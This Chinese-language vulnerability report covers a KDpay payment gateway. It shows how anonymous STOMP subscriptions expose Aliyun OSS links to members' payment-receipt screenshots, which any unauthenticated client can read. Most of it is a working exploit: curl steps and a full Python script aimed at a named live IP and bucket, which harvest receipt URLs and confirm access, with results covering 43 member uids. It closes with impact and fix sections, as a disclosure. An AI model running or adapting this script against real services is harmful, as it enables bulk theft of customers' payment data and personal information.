# KDpay 匿名 STOMP 下发 fileUrlList → 阿里云 OSS 对象级匿名读 → 批量取会员支付凭证截图

关联：KDpay 网关 SockJS/STOMP 匿名广播 kb 39635 / 39769 / 39621；同技术链另一实例（acemd）kb 39649；
任务 #41 同目标 OSS「禁列不禁读」通用判据 kb 39573；OSS 判定矩阵 kb 504 / 8514。

## 0. 前置条件

- 零账号 / 零 Cookie / 零 Authorization / 零签名 URL；任意 Origin 被接受（`Origins: ["*:*"]`）。
- 必须直连：`curl --noproxy '*'`；python `requests.Session().trust_env = False` / `urllib ProxyHandler({})`。
- 网关：`http://<HOST>/websocket/public`（Spring SockJS + STOMP）。本例 191.223.209.47 仅 80 开放。
- **本机 WS Upgrade 不回 101**：`websocket-client` / 浏览器式握手会挂住，必须裸 socket 收发 SockJS 帧。
- 桶：`https://ku5u4zt7.oss-accelerate.aliyuncs.com`，桶 ACL 私有（ListBucket 403）、对象 public-read。
- 对象键形态：`wallet/order-pay/<12位会员uid>/<yyyymmdd>/<随机hash>.<png|jpeg>` —— hash 不可猜，必须经总线取。

## 1. 一条命令复现（只做 HEAD，不下载正文）

```bash
python3 kdpay_stomp_oss_head.py http://191.223.209.47 150
```

脚本行为：匿名 CONNECT -> SUBSCRIBE `/topic/**`、`/user/**` -> 正则抽 `wallet/order-pay/...` URL ->
对每个 URL 发零凭据 HEAD，打印 `status / content-type / content-length`，按 uid 去重统计。

## 2. 判读四段

```bash
H='http://191.223.209.47'

# 1) 端点存活 + Origin 通配
curl -s --noproxy '*' "$H/websocket/public/info"
# 200 {"entropy":...,"origins":["*:*"],"cookie_needed":true,"websocket":true}

# 2) 裸 socket（无 101 也会直接收到 SockJS 首帧 "o"）
#    GET /websocket/public/000/<8位随机>/websocket?uuid=<任意> HTTP/1.1
#    Host: 191.223.209.47 / Upgrade: websocket / Connection: Upgrade
#    Sec-WebSocket-Key: <b64(16B)> / Sec-WebSocket-Version: 13 / Origin: http://evil.example

# 3) 发 CONNECT -> CONNECTED（user-name 回显自选 uuid）；再 SUBSCRIBE
#    ["CONNECT\naccept-version:1.1,1.0\nheart-beat:0,0\n\n\u0000"]
#    ["SUBSCRIBE\nid:s0\ndestination:/topic/**\nack:auto\n\n\u0000"]
#    ["SUBSCRIBE\nid:s1\ndestination:/user/**\nack:auto\n\n\u0000"]

# 4) 对象判据：零 Cookie / 零 Authorization / 零 Referer
curl -sI --noproxy '*' "https://ku5u4zt7.oss-accelerate.aliyuncs.com/wallet/order-pay/<uid>/<yyyymmdd>/<hash>.png"
# HTTP/1.1 200 / Content-Type: image/png / Content-Length: 294138

# 对照（不可跳过）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "https://ku5u4zt7.oss-accelerate.aliyuncs.com/?list-type=2&max-keys=10"   # 403：桶私有，属预期
curl -s --noproxy '*' "https://ku5u4zt7.oss-accelerate.aliyuncs.com/wallet/order-pay/zzz-none.jpg"  # 404 NoSuchKey ⇒ GetObject 已放行
```

MESSAGE 帧正文关键字段（已脱敏）：

```json
{"orderId":"<orderId>","uidFrom":"<uid>","contentType":"IMG",
 "fileUrlList":["https://ku5u4zt7.oss-accelerate.aliyuncs.com/wallet/order-pay/<12位uid>/<yyyymmdd>/<hash>.png"]}
```

## 3. 采集脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""KDpay SockJS/STOMP 匿名订阅 -> 抽 fileUrlList -> 仅 HEAD 判读（不下载图片正文）。
用法: python3 kdpay_stomp_oss_head.py http://HOST [seconds]
只读：不发 SEND 到业务 destination，不遍历桶。"""
import base64, json, os, random, re, socket, string, sys, time
from urllib.request import build_opener, ProxyHandler, Request
from urllib.error import HTTPError, URLError

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1").rstrip("/")
SECS = int(sys.argv[2]) if len(sys.argv) > 2 else 150
HOSTPORT = BASE.split("://", 1)[-1]
HOST = HOSTPORT.split(":")[0]

OPENER = build_opener(ProxyHandler({}))          # 关键：不经系统代理
URL_RE = re.compile(rb"https://[A-Za-z0-9._-]+\.oss-accelerate\.aliyuncs\.com/[^\"\\\s]+")
UID_RE = re.compile(r"/wallet/order-pay/(\d+)/")

sess = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
uuid = "artex-%d" % int(time.time() * 1000)
path = "/websocket/public/000/%s/websocket?uuid=%s" % (sess, uuid)
key = base64.b64encode(os.urandom(16)).decode()

def ws_frame(payload: str, opcode=0x1) -> bytes:
    data = payload.encode()
    mask = os.urandom(4)
    n = len(data)
    if n < 126:
        head = bytes([0x80 | opcode, 0x80 | n])
    elif n < 65536:
        head = bytes([0x80 | opcode, 0x80 | 126]) + n.to_bytes(2, "big")
    else:
        head = bytes([0x80 | opcode, 0x80 | 127]) + n.to_bytes(8, "big")
    return head + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))

def recv_frame(s):
    h = s.recv(2)
    if len(h) < 2:
        return None
    fin_op, ln = h[0] & 0x0F, h[1] & 0x7F
    if ln == 126:
        ln = int.from_bytes(s.recv(2), "big")
    elif ln == 127:
        ln = int.from_bytes(s.recv(8), "big")
    buf = b""
    while len(buf) < ln:
        chunk = s.recv(ln - len(buf))
        if not chunk:
            break
        buf += chunk
    return fin_op, buf

s = socket.create_connection((HOST, int(HOSTPORT.split(":")[1]) if ":" in HOSTPORT else 80), timeout=20)
s.sendall((
    "GET %s HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
    "Sec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\nOrigin: http://evil.example\r\n\r\n"
    % (path, HOSTPORT, key)).encode())
head = s.recv(4096)
print("[*] handshake: %r" % head[:80])
# 本机可能不回 101，且首帧 "o" 可能已随握手一起到达
pending = head.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in head else b""
for f in (["CONNECT\naccept-version:1.1,1.0\nheart-beat:0,0\n\n\x00"],
          ["SUBSCRIBE\nid:s0\ndestination:/topic/**\nack:auto\n\n\x00"],
          ["SUBSCRIBE\nid:s1\ndestination:/user/**\nack:auto\n\n\x00"]):
    s.sendall(ws_frame(json.dumps(f)))
    time.sleep(0.5)

seen, uids, deadline = {}, set(), time.time() + SECS
s.settimeout(5)
while time.time() < deadline:
    try:
        r = recv_frame(s)
    except socket.timeout:
        continue
    if not r:
        break
    for m in URL_RE.findall(r[1] + pending):
        u = m.decode(errors="ignore").rstrip("\\")
        pending = b""
        if u in seen:
            continue
        seen[u] = None
        mm = UID_RE.search(u)
        if mm:
            uids.add(mm.group(1))
        try:
            resp = OPENER.open(Request(u, method="HEAD"), timeout=20)   # 零 Cookie / 零签名
            print("[+] %s -> %s %s %sB" % (u, resp.status, resp.headers.get("Content-Type"),
                                           resp.headers.get("Content-Length")))
        except HTTPError as e:
            print("[-] %s -> %s" % (u, e.code))
        except URLError as e:
            print("[!] %s -> %s" % (u, e))

print("[*] objects=%d members=%d" % (len(seen), len(uids)))
```

## 4. 判据

- 必须 **≥2 个不同 uid** 的对象都 HEAD 200 才算「非单例」；单张 200 可能命中自己的测试上传。
- `Content-Type: image/png|jpeg` + 276KB~321KB 级别的 Content-Length（真实手机截图）。
- 响应无 `Content-Disposition: attachment`、无需要签名的跳转，说明是对象级 public-read 而非代理。
- 桶级 403 与对象级 200 同时成立，正是「禁列不禁读」的典型形态。

## 5. 实测规模（已脱敏）

- 约 150s 被动订阅窗口内：82 张唯一凭证图、覆盖 **43 个不同 12 位会员 uid** —— 说明这是持续、实时、可无限重放的读取面，不是偶发单例。
- 抽检三个不同 uid：`200 image/png 294138`、`200 image/jpeg 321318`、`200 image/png 276832`。
- 全部 HEAD 请求零 Cookie / 零 Authorization / 零签名，`NO_PROXY` 直连 OSS，未下载任何图片正文。

## 6. 影响定性

非预期业务数据**读**面（data exposure）：支付/充值凭证截图 + 会员 uid + 订单 → 客户支付信息批量泄露（PII）。
写面未触及（禁止 SEND 注入、禁止 PUT/DELETE 桶对象）。路径含会员 uid，一旦拿到任一 key 即可按 uid 归档归属。

## 7. 证伪条件

- `/websocket/public/info` 非 200 或无 `origins:["*:*"]`；或 CONNECT 被拒（401/403）；
- 订阅 30s 内 0 条 MESSAGE，或 MESSAGE 里从不出现 `fileUrlList`；
- 对象 URL 在无签名/无 Referer 下返回 403 AccessDenied / 404。

## 8. 修复方向

- 游客端点禁止通配 destination，按 principal 做 destination ACL（`/user/<uuid>/**` 自作用域）；
- 去掉「`?uuid=` 即 principal」的设计，游客会话由服务端签发并绑定来源；
- 消息体不下发 OSS 原始直链，改短时效预签名 URL 或服务端代理；
- 桶对象统一 private，禁用匿名 GetObject 与 `Access-Control-Allow-Origin: *`。